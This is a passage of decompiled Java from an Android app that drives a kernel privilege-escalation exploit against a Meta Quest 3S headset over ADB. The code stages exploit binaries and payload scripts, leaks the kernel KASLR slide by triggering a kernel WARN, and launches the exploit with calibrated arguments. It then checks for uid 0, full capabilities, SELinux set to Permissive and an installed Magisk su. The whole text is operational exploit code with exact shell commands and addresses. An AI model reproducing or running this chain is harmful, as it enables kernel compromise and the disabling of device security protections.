package com.kuki.kukimisu;

import com.kuki.kukimisu.FlowResult;
import com.trinadhthatakula.wadb.WadbShellResult;
import java.io.IOException;
import java.util.ArrayList;
import java.util.Collection;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.regex.Pattern;
import kotlin.Metadata;
import kotlin.Result;
import kotlin.ResultKt;
import kotlin.TuplesKt;
import kotlin.Unit;
import kotlin.collections.ArraysKt;
import kotlin.collections.CollectionsKt;
import kotlin.collections.MapsKt;
import kotlin.jvm.functions.Function1;
import kotlin.jvm.functions.Function3;
import kotlin.jvm.internal.DefaultConstructorMarker;
import kotlin.jvm.internal.Intrinsics;
import kotlin.jvm.internal.Ref;
import kotlin.text.Charsets;
import kotlin.text.MatchResult;
import kotlin.text.Regex;
import kotlin.text.RegexOption;
import kotlin.text.StringsKt;

/* compiled from: RootFlow.kt */
@Metadata(d1 = {"\u0000<\n\u0002\u0018\u0002\n\u0002\u0010\u0000\n\u0000\n\u0002\u0018\u0002\n\u0002\u0010\u000e\n\u0002\u0010\b\n\u0002\u0010\u000b\n\u0002\u0018\u0002\n\u0000\n\u0002\u0018\u0002\n\u0002\u0010\u0002\n\u0002\b\u0004\n\u0002\u0018\u0002\n\u0002\b\n\n\u0002\u0018\u0002\n\u0002\b\u0004\u0018\u0000 \u001d2\u00020\u0001:\u0002\u001c\u001dB;\u0012\u001e\u0010\u0002\u001a\u001a\u0012\u0004\u0012\u00020\u0004\u0012\u0004\u0012\u00020\u0005\u0012\u0004\u0012\u00020\u0006\u0012\u0004\u0012\u00020\u00070\u0003\u0012\u0012\u0010\b\u001a\u000e\u0012\u0004\u0012\u00020\u0004\u0012\u0004\u0012\u00020\n0\t¢\u0006\u0004\b\u000b\u0010\fJ\u000e\u0010\u000e\u001a\u00020\u000f2\u0006\u0010\u0010\u001a\u00020\u0004J\u0010\u0010\u0011\u001a\u00020\u000f2\u0006\u0010\u0010\u001a\u00020\u0004H\u0002J\"\u0010\u0012\u001a\u00020\u00072\u0006\u0010\u0013\u001a\u00020\u00042\u0006\u0010\u0014\u001a\u00020\u00052\b\b\u0002\u0010\u0015\u001a\u00020\u0006H\u0002J\b\u0010\u0016\u001a\u00020\u0004H\u0002J\u0010\u0010\u0017\u001a\u00020\u00042\u0006\u0010\u0018\u001a\u00020\u0007H\u0002J\u0010\u0010\u0019\u001a\u00020\u001a2\u0006\u0010\u001b\u001a\u00020\u0004H\u0002R&\u0010\u0002\u001a\u001a\u0012\u0004\u0012\u00020\u0004\u0012\u0004\u0012\u00020\u0005\u0012\u0004\u0012\u00020\u0006\u0012\u0004\u0012\u00020\u00070\u0003X\u0082\u0004¢\u0006\u0002\n\u0000R\u001a\u0010\b\u001a\u000e\u0012\u0004\u0012\u00020\u0004\u0012\u0004\u0012\u00020\n0\tX\u0082\u0004¢\u0006\u0002\n\u0000R\u000e\u0010\r\u001a\u00020\u0006X\u0082\u000e¢\u0006\u0002\n\u0000¨\u0006\u001e"}, d2 = {"Lcom/kuki/kukimisu/RootFlow;", "", "shell", "Lkotlin/Function3;", "", "", "", "Lcom/trinadhthatakula/wadb/WadbShellResult;", "log", "Lkotlin/Function1;", "", "<init>", "(Lkotlin/jvm/functions/Function3;Lkotlin/jvm/functions/Function1;)V", "touched", "run", "Lcom/kuki/kukimisu/FlowResult;", "stagePath", "runInner", "exec", "command", "timeoutMs", "retryable", "precheckCmd", "combined", "r", "parseFilterWarn", "Lcom/kuki/kukimisu/RootFlow$FilterWarn;", "logText", "FilterWarn", "Companion", "app_release"}, k = 1, mv = {2, 2, 0}, xi = 48)
/* loaded from: classes.dex */
public final class RootFlow {
    private static final String BOOT_MARKER_PATH = "/data/local/tmp/buffter_app_boot_marker";
    public static final String DEVICE_BUILD = "4183210031400610";
    public static final String DEVICE_KERNEL = "5.10.252-ge3ce31dc3774";
    public static final String DEVICE_NAME = "panther";
    private static final String EXPLOIT_ARGS = "16000 600 100 30000 200 20000 5000 100000 200 1 auto auto 1 1 64 1 5";
    private static final String PAYLOAD_DEVICE_NAME = "cranberry_payload.sh";
    private static final long SLIDE_MASK = 2097151;
    private final Function1<String, Unit> log;
    private final Function3<String, Integer, Boolean, WadbShellResult> shell;
    private boolean touched;

    /* renamed from: Companion, reason: from kotlin metadata */
    public static final Companion INSTANCE = new Companion(null);
    public static final String APK_SHA256 = "bbf0a5ffa7f170f0a5304facab5b3968add50101e2aff09ecc0e6c9f61580e03";
    private static final Map<String, String> EXPECTED_HASHES = MapsKt.mapOf(TuplesKt.to("wq7x_run", "803c197d71654866a576daa7ef7ce1ac17ac93a5d4b7a68ecbb16250d5e2792e"), TuplesKt.to("wq7x_kprobe", "343771e9a7429ce899b42a13d004155a143fc460fdcccaeffcfca0a144013b82"), TuplesKt.to("buffter_payload.sh", "d16fbee12664b61578556a638b6a4c6c1060613051e412d0e1ce6ae4091883b3"), TuplesKt.to("session.sh", "a4749a81a48e0cec8d22210b470a737d890257aac55066e95b1b6f180911e221"), TuplesKt.to("singularity_magisk.sh", "9be9239aca86544bbd06ff7311e07ea201045ac05cf47e5a2651473dd95db379"), TuplesKt.to("guard.sh", "a1987bfb408706e4b4480dfcc178362109af05e704adad0d60e98614a7cac98f"), TuplesKt.to("librootbeer_su.so", "cbf45960c2087c48b8e612e9bdec15fef161efa536d42be0eb57f1f0ab9dc04c"), TuplesKt.to("singularity-Magisk.apk", APK_SHA256), TuplesKt.to("asuid", "fa951279fb7f4aa598664a1813bc90e9b0116d00305cc625907e2d9c5df00df5"), TuplesKt.to("submount", "699d02403ebe0fe36e0367292fd87bd056cce9a4dc99b5037e77db4d83bfebf1"), TuplesKt.to("fixdir", "7bd0b0ec1bcb0e2605a232a550c6991a2ca484e1b0610a88933e732f2d52066c"), TuplesKt.to("rb_daemon", "aa0235f228ecdd48d743d0f32bdd1d23567f865a11e6d9846c11d1887a23e3f9"), TuplesKt.to("rb_su", "9e43f3e238aebfd4c802a1ad57488a9d3fda839a3964d7507a77dd0fa1f35a5c"));
    private static final long STATIC_CTYPE = Long.parseUnsignedLong("ffffffc009edf178", 16);
    private static final long MAX_SLIDE = Long.parseUnsignedLong("3f0000000000", 16);
    private static final List<String> ASSET_NAMES = CollectionsKt.listOf((Object[]) new String[]{"wq7x_run", "wq7x_kprobe", "buffter_payload.sh", "session.sh", "singularity_magisk.sh", "guard.sh", "librootbeer_su.so", "singularity-Magisk.apk", "asuid", "submount", "fixdir", "rb_daemon", "rb_su"});
    private static final List<String> proofPrefixes = CollectionsKt.listOf((Object[]) new String[]{"BOOT_ID", "KASLR_LOGCAT", "KASLR slide=", "STAGE1_HIT", "STAGE1_LEAK", "STAGE2_PREP_HIT", "STAGE2_FINAL_ARMED", "STAGE2_FINAL_HIT", "ROOT_RESULT", "===== buffter payload bridge =====", "BUFFTER_PAYLOAD_START", "BRIDGE_PID=", "uid=0(root)", "CapEff:", "BRIDGE_ENFORCE_RAW=", "BRIDGE_GETENFORCE=", "BRIDGE_CONTEXT=", "SESSION_RC=", "BRIDGE_ENFORCE_AFTER_RAW=", "BRIDGE_GETENFORCE_AFTER=", "BUFFTER_PAYLOAD_DONE", "EXPLOIT_RC="});

    /* JADX WARN: Multi-variable type inference failed */
    public RootFlow(Function3<? super String, ? super Integer, ? super Boolean, WadbShellResult> shell, Function1<? super String, Unit> log) {
        Intrinsics.checkNotNullParameter(shell, "shell");
        Intrinsics.checkNotNullParameter(log, "log");
        this.shell = shell;
        this.log = log;
    }

    public final FlowResult run(String stagePath) {
        Object m22constructorimpl;
        Intrinsics.checkNotNullParameter(stagePath, "stagePath");
        try {
            return runInner(stagePath);
        } catch (Exception e) {
            String str = null;
            if (this.touched) {
                try {
                    Result.Companion companion = Result.INSTANCE;
                    m22constructorimpl = Result.m22constructorimpl(StringsKt.trim((CharSequence) this.exec("tail -n 25 /data/local/tmp/buffter_exploit.log 2>/dev/null", 5000, false).getStdout()).toString());
                } catch (Throwable th) {
                    Result.Companion companion2 = Result.INSTANCE;
                    m22constructorimpl = Result.m22constructorimpl(ResultKt.createFailure(th));
                }
                if (Result.m28isFailureimpl(m22constructorimpl)) {
                    m22constructorimpl = null;
                }
                String str2 = (String) m22constructorimpl;
                if (str2 != null && str2.length() > 0) {
                    str = str2;
                }
            }
            String message = e.getMessage();
            if (message == null) {
                message = e.toString();
            }
            return new FlowResult.Failure(message, this.touched, str);
        }
    }

    private final FlowResult runInner(final String stagePath) {
        String str;
        String str2;
        List<String> groupValues;
        String str3;
        List<String> groupValues2;
        List<String> groupValues3;
        List<String> groupValues4;
        String str4;
        Integer intOrNull;
        List<String> groupValues5;
        String str5;
        List<String> groupValues6;
        this.log.invoke("== Checking the headset ==");
        WadbShellResult exec$default = exec$default(this, precheckCmd(), 30000, false, 4, null);
        String stdout = exec$default.getStdout();
        String str6 = stdout;
        if (StringsKt.isBlank(str6)) {
            throw new IOException("Could not read headset properties: " + combined(exec$default));
        }
        Companion companion = INSTANCE;
        String marked = companion.marked(stdout, "BOOT_ID");
        String str7 = marked;
        if (str7.length() == 0) {
            throw new IOException("Could not read the boot id through ADB.");
        }
        if (!new Regex("[0-9a-fA-F-]{8,64}").matches(str7)) {
            throw new IOException("The boot id has an unexpected value: '" + marked + "'.");
        }
        String marked2 = companion.marked(stdout, "DEVICE");
        if (!Intrinsics.areEqual(marked2, DEVICE_NAME)) {
            throw new IOException("BUFFTER is Quest 3S (panther) only; this headset reports '" + marked2 + "'.");
        }
        String marked3 = companion.marked(stdout, "KERNEL");
        if (!Intrinsics.areEqual(marked3, DEVICE_KERNEL)) {
            throw new IOException("BUFFTER is calibrated for 5.10.252-ge3ce31dc3774 only; this headset runs '" + marked3 + "'. Refusing to guess addresses.");
        }
        String marked4 = companion.marked(stdout, "BUILD");
        if (!Intrinsics.areEqual(marked4, DEVICE_BUILD)) {
            throw new IOException("BUFFTER requires build 4183210031400610; this headset is on '" + marked4 + "'. Refusing to guess addresses.");
        }
        this.log.invoke("  Quest 3S - kernel " + marked3 + " - build " + marked4 + " - boot " + marked);
        String marked5 = companion.marked(stdout, "SHELL_ID");
        String marked6 = companion.marked(stdout, "SU_ID");
        if (StringsKt.contains$default((CharSequence) marked5, (CharSequence) "uid=0", false, 2, (Object) null) || StringsKt.contains$default((CharSequence) marked6, (CharSequence) "uid=0", false, 2, (Object) null)) {
            String str8 = marked6;
            if (str8.length() != 0) {
                marked5 = str8;
            }
            String str9 = marked5;
            this.log.invoke("Root is already active on this boot.");
            this.log.invoke("  " + str9);
            return new FlowResult.AlreadyRoot(str9);
        }
        if (Intrinsics.areEqual(companion.marked(stdout, "APP_BOOT_MARKER"), marked)) {
            throw new IOException("A probe or exploit was already started on this boot (" + marked + "). Reboot the headset before retrying.");
        }
        if (StringsKt.contains$default((CharSequence) companion.marked(stdout, "PREV_BOOT"), (CharSequence) ("BOOT_ID actual=" + marked), false, 2, (Object) null)) {
            throw new IOException("An exploit run is already recorded for this boot (" + marked + "). Reboot the headset before retrying.");
        }
        String marked7 = companion.marked(stdout, "ENFORCE");
        String marked8 = companion.marked(stdout, "ENFORCE_RAW");
        if (!Intrinsics.areEqual(marked7, "Enforcing") || !Intrinsics.areEqual(marked8, "1")) {
            throw new IOException("SELinux is '" + marked7 + "' (raw=" + marked8 + ") before the exploit. Reboot the headset and retry from a fresh boot.");
        }
        MatchResult find$default = Regex.find$default(new Regex("(?s)PROCS_BEGIN\\n(.*?)\\nPROCS_END"), str6, 0, 2, null);
        if (find$default == null || (groupValues6 = find$default.getGroupValues()) == null || (str = groupValues6.get(1)) == null) {
            str = "";
        }
        List<String> lines = StringsKt.lines(str);
        ArrayList arrayList = new ArrayList();
        for (Object obj : lines) {
            String str10 = (String) obj;
            if (StringsKt.contains$default((CharSequence) str10, (CharSequence) "wq7x_run", false, 2, (Object) null) || StringsKt.contains$default((CharSequence) str10, (CharSequence) "wq7x_kprobe", false, 2, (Object) null)) {
                arrayList.add(obj);
            }
        }
        ArrayList arrayList2 = arrayList;
        if (!arrayList2.isEmpty()) {
            throw new IOException("Another probe or exploit is already running: " + CollectionsKt.joinToString$default(arrayList2, "; ", null, null, 0, null, null, 62, null) + ". Wait or reboot.");
        }
        this.log.invoke("== Staging payload files ==");
        List<String> list = ASSET_NAMES;
        String joinToString$default = CollectionsKt.joinToString$default(list, "\n", null, null, 0, null, new Function1() { // from class: com.kuki.kukimisu.RootFlow$$ExternalSyntheticLambda0
            @Override // kotlin.jvm.functions.Function1
            public final Object invoke(Object obj2) {
                CharSequence runInner$lambda$4;
                runInner$lambda$4 = RootFlow.runInner$lambda$4(stagePath, (String) obj2);
                return runInner$lambda$4;
            }
        }, 30, null);
        ArrayList arrayList3 = new ArrayList();
        for (Object obj2 : list) {
            String str11 = (String) obj2;
            if (!Intrinsics.areEqual(str11, "librootbeer_su.so") && !Intrinsics.areEqual(str11, "singularity-Magisk.apk")) {
                arrayList3.add(obj2);
            }
        }
        String joinToString$default2 = CollectionsKt.joinToString$default(arrayList3, " ", null, null, 0, null, new Function1() { // from class: com.kuki.kukimisu.RootFlow$$ExternalSyntheticLambda1
            @Override // kotlin.jvm.functions.Function1
            public final Object invoke(Object obj3) {
                CharSequence runInner$lambda$6;
                runInner$lambda$6 = RootFlow.runInner$lambda$6((String) obj3);
                return runInner$lambda$6;
            }
        }, 30, null);
        Companion companion2 = INSTANCE;
        int i = 1;
        WadbShellResult exec$default2 = exec$default(this, companion2.lines("cd /data/local/tmp || exit 1", "mkdir -p rb 2>/dev/null", "chmod 0777 /data/local/tmp /data/local/tmp/rb 2>/dev/null", joinToString$default, "chmod 755 " + joinToString$default2, "chmod 644 librootbeer_su.so singularity-Magisk.apk", "echo STAGE_COPIED"), 40000, false, 4, null);
        if (!StringsKt.contains$default((CharSequence) exec$default2.getStdout(), (CharSequence) "STAGE_COPIED", false, 2, (Object) null) || StringsKt.contains$default((CharSequence) exec$default2.getStdout(), (CharSequence) "CP_FAIL_", false, 2, (Object) null) || exec$default2.getExitCode() != 0) {
            throw new IOException("Staging failed on the headset: " + combined(exec$default2));
        }
        WadbShellResult exec$default3 = exec$default(this, companion2.lines("cd /data/local/tmp || exit 1", "rm -f buffter_exploit.log buffter_kaslr.log test_payload_result session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log", ": > session.log", ": > rootbeer_payload_result", ": > rootbeer_result", ": > rootbeer_daemon.log", ": > rootbeer_guard.log", "chmod 0666 session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log", "sha256sum " + CollectionsKt.joinToString$default(ASSET_NAMES, " ", null, null, 0, null, new Function1() { // from class: com.kuki.kukimisu.RootFlow$$ExternalSyntheticLambda2
            @Override // kotlin.jvm.functions.Function1
            public final Object invoke(Object obj3) {
                CharSequence runInner$lambda$7;
                runInner$lambda$7 = RootFlow.runInner$lambda$7((String) obj3);
                return runInner$lambda$7;
            }
        }, 30, null), "echo STAGE_READY"), 20000, false, 4, null);
        if (!StringsKt.contains$default((CharSequence) exec$default3.getStdout(), (CharSequence) "STAGE_READY", false, 2, (Object) null)) {
            throw new IOException("Could not prepare device logs: " + combined(exec$default3));
        }
        LinkedHashMap linkedHashMap = new LinkedHashMap();
        Iterator<String> it = StringsKt.lines(exec$default3.getStdout()).iterator();
        while (it.hasNext()) {
            MatchResult find$default2 = Regex.find$default(new Regex("^([0-9a-fA-F]{64})\\s+(.+)$"), StringsKt.trim((CharSequence) it.next()).toString(), 0, 2, null);
            if (find$default2 != null) {
                String obj3 = StringsKt.trim((CharSequence) find$default2.getGroupValues().get(2)).toString();
                String lowerCase = find$default2.getGroupValues().get(i).toLowerCase(Locale.ROOT);
                Intrinsics.checkNotNullExpressionValue(lowerCase, "toLowerCase(...)");
                linkedHashMap.put(obj3, lowerCase);
            }
            i = 1;
        }
        for (String str12 : ASSET_NAMES) {
            String str13 = EXPECTED_HASHES.get(str12);
            if (str13 == null) {
                throw new IOException("No expected hash is recorded for staged file " + str12 + ".");
            }
            Companion companion3 = INSTANCE;
            String str14 = (String) linkedHashMap.get(companion3.deviceName(str12));
            if (!Intrinsics.areEqual(str14, str13)) {
                throw new IOException("Staged hash mismatch for " + companion3.deviceName(str12) + ": got '" + str14 + "', expected " + str13 + ".");
            }
        }
        this.log.invoke("  All " + ASSET_NAMES.size() + " staged hashes match.");
        this.log.invoke("  Recording the one-attempt boot marker.");
        Companion companion4 = INSTANCE;
        WadbShellResult exec$default4 = exec$default(this, companion4.lines("printf '%s\\n' '" + marked + "' > /data/local/tmp/buffter_app_boot_marker || exit 1", "test \"$(cat /data/local/tmp/buffter_app_boot_marker)\" = '" + marked + "' || exit 1", "echo BOOT_MARKER_SET"), 10000, false, 4, null);
        if (!StringsKt.contains$default((CharSequence) exec$default4.getStdout(), (CharSequence) "BOOT_MARKER_SET", false, 2, (Object) null) || exec$default4.getExitCode() != 0) {
            throw new IOException("Could not write the one-attempt boot marker: " + combined(exec$default4));
        }
        this.log.invoke("== Leaking the KASLR slide with one filter probe ==");
        this.touched = true;
        WadbShellResult exec = exec(companion4.lines("echo PROBE_START=$(date '+%m-%d %H:%M:%S')", "cd /data/local/tmp || exit 1", "timeout -k 2 30 ./wq7x_kprobe >buffter_kaslr.log 2>&1", "echo FILTERPROBE_RC=$?", "echo ===KERNEL_TAIL===", "logcat -b kernel -d -t 512"), 45000, false);
        String marked9 = companion4.marked(exec.getStdout(), "FILTERPROBE_RC");
        if (!Intrinsics.areEqual(marked9, "0")) {
            throw new IOException("The filter probe did not exit cleanly (FILTERPROBE_RC=" + marked9 + "). Reboot the headset before retrying.");
        }
        String marked10 = companion4.marked(exec.getStdout(), "PROBE_START");
        if (marked10.length() == 0) {
            throw new IOException("Could not read the probe start time. Reboot the headset before retrying.");
        }
        FilterWarn parseFilterWarn = parseFilterWarn(StringsKt.substringAfter(exec.getStdout(), "===KERNEL_TAIL===", ""));
        if (parseFilterWarn.getBlocks() < 1 || parseFilterWarn.getX28() == 0 || parseFilterWarn.getStamp().length() == 0) {
            throw new IOException("The single filter probe produced no fresh process_preds+0x6c8 WARN (matching blocks=" + parseFilterWarn.getBlocks() + "). Reboot, reconnect ADB and retry.");
        }
        if (parseFilterWarn.getStamp().compareTo(marked10) < 0) {
            throw new IOException("The newest helper WARN (" + parseFilterWarn.getStamp() + ") predates this probe (" + marked10 + "); no fresh WARN was produced. Reboot and retry.");
        }
        long x28 = parseFilterWarn.getX28();
        long j = STATIC_CTYPE;
        if (Long.compareUnsigned(x28, j) <= 0) {
            throw new IOException("Fresh WARN x28 " + companion4.hex(x28) + " is below static _ctype " + companion4.hex(j) + ". Reboot before retrying.");
        }
        long j2 = x28 - j;
        if ((j2 & SLIDE_MASK) != 0) {
            throw new IOException("The slide is not 2 MiB aligned: " + companion4.hex(j2) + ". Reboot before retrying.");
        }
        if (j2 == 0 || Long.compareUnsigned(j2, MAX_SLIDE) > 0) {
            throw new IOException("The slide is not plausible: " + companion4.hex(j2) + ". Reboot before retrying.");
        }
        this.log.invoke("  fresh WARN at " + parseFilterWarn.getStamp() + " blocks=" + parseFilterWarn.getBlocks() + " x28=" + companion4.hex(x28) + " slide=" + companion4.hex(j2));
        this.log.invoke("  static _ctype=" + companion4.hex(j));
        this.log.invoke("== Running the hardened exploit (one attempt) ==");
        WadbShellResult exec2 = exec(companion4.lines("cd /data/local/tmp || exit 1", "rm -f buffter_exploit.log", "setsid sh -c './wq7x_run 16000 600 100 30000 200 20000 5000 100000 200 1 auto auto 1 1 64 1 5 " + Long.toHexString(j2) + " >buffter_exploit.log 2>&1; echo EXPLOIT_RC=$? >>buffter_exploit.log' >/dev/null 2>&1 </dev/null &", "echo EXPLOIT_STARTED=$!", "sleep 2", "timeout 900 sh -c 'while ! grep -q BUFFTER_PAYLOAD_DONE buffter_exploit.log 2>/dev/null && ! grep -q EXPLOIT_RC buffter_exploit.log 2>/dev/null; do sleep 0.2; done'", "if grep -q BUFFTER_PAYLOAD_DONE buffter_exploit.log 2>/dev/null; then", "  grep -E '^(BOOT_ID|KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== buffter payload bridge =====|BUFFTER_PAYLOAD_START|BRIDGE_PID=|uid=0\\(root\\)|CapEff:|BRIDGE_ENFORCE_RAW=|BRIDGE_GETENFORCE=|BRIDGE_CONTEXT=|SESSION_RC=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE_AFTER=|BUFFTER_PAYLOAD_DONE|EXPLOIT_RC=)' buffter_exploit.log 2>/dev/null", "else", "  tail -n 12 buffter_exploit.log 2>/dev/null", "fi"), 930000, false);
        if (!StringsKt.contains$default((CharSequence) exec2.getStdout(), (CharSequence) "EXPLOIT_STARTED=", false, 2, (Object) null)) {
            throw new IOException("Could not start the exploit: " + combined(exec2));
        }
        List<String> lines2 = StringsKt.lines(exec2.getStdout());
        ArrayList arrayList4 = new ArrayList();
        for (Object obj4 : lines2) {
            if (!StringsKt.startsWith$default((String) obj4, "EXPLOIT_STARTED=", false, 2, (Object) null)) {
                arrayList4.add(obj4);
            }
        }
        String joinToString$default3 = CollectionsKt.joinToString$default(arrayList4, "\n", null, null, 0, null, null, 62, null);
        MatchResult find$default3 = Regex.find$default(new Regex("BUFFTER_PAYLOAD_DONE rc=(\\d+)"), joinToString$default3, 0, 2, null);
        if (find$default3 == null) {
            List<String> lines3 = StringsKt.lines(joinToString$default3);
            ArrayList arrayList5 = new ArrayList();
            for (Object obj5 : lines3) {
                if (!StringsKt.isBlank((String) obj5)) {
                    arrayList5.add(obj5);
                }
            }
            throw new IOException("The exploit/payload did not finish or exited without its done marker. Last device output:\n" + CollectionsKt.joinToString$default(CollectionsKt.takeLast(arrayList5, 12), "\n", null, null, 0, null, null, 62, null));
        }
        String str15 = find$default3.getGroupValues().get(1);
        if (!Intrinsics.areEqual(str15, "0")) {
            throw new IOException("The BUFFTER payload returned rc=" + str15 + ". Reboot before retrying.");
        }
        if (!StringsKt.contains$default((CharSequence) joinToString$default3, (CharSequence) "SESSION_RC=0", false, 2, (Object) null)) {
            throw new IOException("The payload bridge finished without SESSION_RC=0. Reboot before retrying.");
        }
        if (!StringsKt.contains$default((CharSequence) joinToString$default3, (CharSequence) "STAGE1_LEAK", false, 2, (Object) null) || !StringsKt.contains$default((CharSequence) joinToString$default3, (CharSequence) "STAGE2_FINAL_ARMED", false, 2, (Object) null)) {
            throw new IOException("The exploit log is missing stage-1/stage-2 markers. Reboot before retrying.");
        }
        Companion companion5 = INSTANCE;
        if (!new Regex("(?m)^KASLR slide=" + Pattern.quote(companion5.hex(j2)) + " ").containsMatchIn(joinToString$default3)) {
            throw new IOException("The exploit did not use the slide derived from the fresh WARN (" + companion5.hex(j2) + "). Reboot before retrying.");
        }
        if (!new Regex("CapEff:\\s*000001ffffffffff").containsMatchIn(joinToString$default3)) {
            throw new IOException("The payload bridge did not report the full capability set (CapEff=000001ffffffffff).");
        }
        if (!new Regex("(?m)^BRIDGE_ENFORCE_RAW=0$").containsMatchIn(joinToString$default3)) {
            throw new IOException("The payload bridge did not report SELinux raw enforce 0.");
        }
        if (!new Regex("(?m)^BRIDGE_GETENFORCE_AFTER=Permissive$").containsMatchIn(joinToString$default3)) {
            throw new IOException("The payload bridge did not report SELinux permissive after the session.");
        }
        ArrayList arrayList6 = new ArrayList();
        ArrayList arrayList7 = arrayList6;
        arrayList7.add("--- exploit and payload proof (from device) ---");
        for (String str16 : StringsKt.lines(joinToString$default3)) {
            List<String> list2 = proofPrefixes;
            if (!(list2 instanceof Collection) || !list2.isEmpty()) {
                Iterator<T> it2 = list2.iterator();
                while (true) {
                    if (!it2.hasNext()) {
                        break;
                    }
                    if (StringsKt.startsWith$default(str16, (String) it2.next(), false, 2, (Object) null)) {
                        arrayList7.add(str16);
                        break;
                    }
                }
            }
        }
        Iterator it3 = arrayList6.iterator();
        while (it3.hasNext()) {
            this.log.invoke("  " + ((String) it3.next()));
        }
        this.log.invoke("== Verifying real root, Magisk su and the full manager ==");
        Companion companion6 = INSTANCE;
        String stdout2 = exec$default(this, companion6.lines("echo ===META_BEGIN===", "echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)", "echo ENFORCE=$(getenforce)", "echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)", "ls -l /system/bin/su /system/bin/magisk 2>/dev/null", "echo ===META_END===", "echo ===RESULT_BEGIN===", "cat /data/local/tmp/rootbeer_result 2>/dev/null", "echo ===RESULT_END===", "echo ===PAYLOAD_RESULT_BEGIN===", "cat /data/local/tmp/rootbeer_payload_result 2>/dev/null", "echo ===PAYLOAD_RESULT_END===", "echo ===SESSION_LOG_BEGIN===", "cat /data/local/tmp/session.log 2>/dev/null", "echo ===SESSION_LOG_END==="), 25000, false, 4, null).getStdout();
        String between = companion6.between(stdout2, "===META_BEGIN===", "===META_END===");
        String marked11 = companion6.marked(between, "BOOT_ID");
        if (!Intrinsics.areEqual(marked11, marked)) {
            throw new IOException("The headset rebooted during the run. Start again on the new boot.");
        }
        String marked12 = companion6.marked(between, "ENFORCE");
        String marked13 = companion6.marked(between, "ENFORCE_RAW");
        if (!Intrinsics.areEqual(marked12, "Permissive") || !Intrinsics.areEqual(marked13, "0")) {
            throw new IOException("SELinux is not Permissive at the end: getenforce=" + marked12 + " raw=" + marked13);
        }
        String str17 = between;
        if (!StringsKt.contains$default((CharSequence) str17, (CharSequence) "/system/bin/su", false, 2, (Object) null) || !StringsKt.contains$default((CharSequence) str17, (CharSequence) "/system/bin/magisk", false, 2, (Object) null)) {
            throw new IOException("/system/bin/su or /system/bin/magisk is missing:\n" + between);
        }
        String stdout3 = exec$default(this, "su -c '" + companion6.lines("echo ===SU_ID===", "id", "echo ===MAGISKD===", "pidof magiskd", "echo ===MAGISK_VER===", "/debug_ramdisk/magisk64 -c 2>/dev/null", "echo ===PM_PATH===", "P=$(pm path com.singularity.magisk | sed -n s/^package://p | head -n 1)", "echo MGR_PATH=$P", "echo ===DUMP===", "dumpsys package com.singularity.magisk", "echo ===PKG_UID===", "pm list packages -U com.singularity.magisk", "echo ===MGR_SHA===", "sha256sum \"$P\"") + "' 2>/dev/null", 30000, false, 4, null).getStdout();
        String markerSection = companion6.markerSection(stdout3, "SU_ID");
        String str18 = markerSection;
        if (!StringsKt.contains$default((CharSequence) str18, (CharSequence) "uid=0", false, 2, (Object) null)) {
            throw new IOException("su did not answer as uid 0: " + markerSection);
        }
        if (!StringsKt.contains$default((CharSequence) str18, (CharSequence) "context=u:r:magisk:s0", false, 2, (Object) null)) {
            throw new IOException("su answered uid 0 outside the Magisk domain: " + markerSection);
        }
        String markerSection2 = companion6.markerSection(stdout3, "MAGISKD");
        if (markerSection2.length() == 0) {
            throw new IOException("su answered as uid 0 but magiskd is not running.");
        }
        String markerSection3 = companion6.markerSection(stdout3, "MAGISK_VER");
        if (!StringsKt.contains$default((CharSequence) markerSection3, (CharSequence) "1db2ceaf", false, 2, (Object) null)) {
            throw new IOException("Magisk version is not the expected Singularity build: '" + markerSection3 + "'");
        }
        MatchResult find$default4 = Regex.find$default(new Regex("^MGR_PATH=(.+)$", RegexOption.MULTILINE), companion6.markerSection(stdout3, "PM_PATH"), 0, 2, null);
        String obj6 = (find$default4 == null || (groupValues5 = find$default4.getGroupValues()) == null || (str5 = groupValues5.get(1)) == null) ? null : StringsKt.trim((CharSequence) str5).toString();
        String str19 = obj6 == null ? "" : obj6;
        if (str19.length() == 0) {
            throw new IOException("The Magisk manager package is not installed (pm path returned no package).");
        }
        String markerSection4 = companion6.markerSection(stdout3, "DUMP");
        MatchResult find$default5 = Regex.find$default(new Regex("versionCode=(\\d+)"), markerSection4, 0, 2, null);
        int intValue = (find$default5 == null || (groupValues4 = find$default5.getGroupValues()) == null || (str4 = groupValues4.get(1)) == null || (intOrNull = StringsKt.toIntOrNull(str4)) == null) ? 0 : intOrNull.intValue();
        MatchResult find$default6 = Regex.find$default(new Regex("versionName=([^\\s]+)"), markerSection4, 0, 2, null);
        String str20 = (find$default6 == null || (groupValues3 = find$default6.getGroupValues()) == null) ? null : groupValues3.get(1);
        String str21 = str20 == null ? "" : str20;
        if (intValue < 30700 || !Intrinsics.areEqual(str21, "1db2ceaf")) {
            throw new IOException("The Magisk manager is not the full Singularity build (versionCode=" + intValue + " versionName=" + str21 + ").");
        }
        String markerSection5 = companion6.markerSection(stdout3, "PKG_UID");
        int i2 = intValue;
        MatchResult find$default7 = Regex.find$default(new Regex("uid:(\\d+)"), markerSection5, 0, 2, null);
        String str22 = (find$default7 == null || (groupValues2 = find$default7.getGroupValues()) == null) ? null : groupValues2.get(1);
        if (str22 == null) {
            str22 = "";
        }
        if (str22.length() == 0) {
            throw new IOException("Could not read the Magisk manager app UID: '" + markerSection5 + "'");
        }
        String markerSection6 = companion6.markerSection(stdout3, "MGR_SHA");
        MatchResult find$default8 = Regex.find$default(new Regex("^([0-9a-fA-F]{64})\\s+", RegexOption.MULTILINE), markerSection6, 0, 2, null);
        if (find$default8 == null || (groupValues = find$default8.getGroupValues()) == null || (str3 = groupValues.get(1)) == null) {
            str2 = null;
        } else {
            str2 = str3.toLowerCase(Locale.ROOT);
            Intrinsics.checkNotNullExpressionValue(str2, "toLowerCase(...)");
        }
        if (str2 == null) {
            str2 = "";
        }
        if (str2.length() == 0) {
            throw new IOException("Could not hash the installed manager APK at " + str19 + " : '" + markerSection6 + "'");
        }
        if (!Intrinsics.areEqual(str2, APK_SHA256)) {
